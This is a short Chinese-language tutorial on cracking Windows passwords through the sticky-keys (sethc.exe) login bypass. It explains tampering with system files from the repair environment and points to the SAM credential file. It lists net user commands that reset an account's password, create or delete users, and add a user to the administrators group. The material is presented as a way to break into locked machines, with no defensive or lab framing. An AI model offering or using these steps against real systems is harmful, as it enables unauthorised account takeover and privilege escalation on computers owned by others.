# 破解windows系统密码

## 一、利用5次shift漏洞破解win7密码

> 1.1、漏洞
```
1、在未登录系统时，连续按5次shift键，弹出程序c:\windows\system32\sethc.exe
2、部分win7及win10系统在未进入系统时，可以通过系统修复漏洞篡改系统文件名
注：如win7或win10系统已修补漏洞
```

> 1.2、破解过程相关知识
```
1、cmd工具路径
c:\windows\system32\cmd

2、用户/账号密码存储位置
c:\windows\system32\config\SAM

3、修改账户密码
net user 用户名 新密码

4、创建一个新用户
net user 用户名 新密码 /add

5、删除用户
net user 用户名 /del

6、提升管理员
net localgroup administrators 用户名 /add
```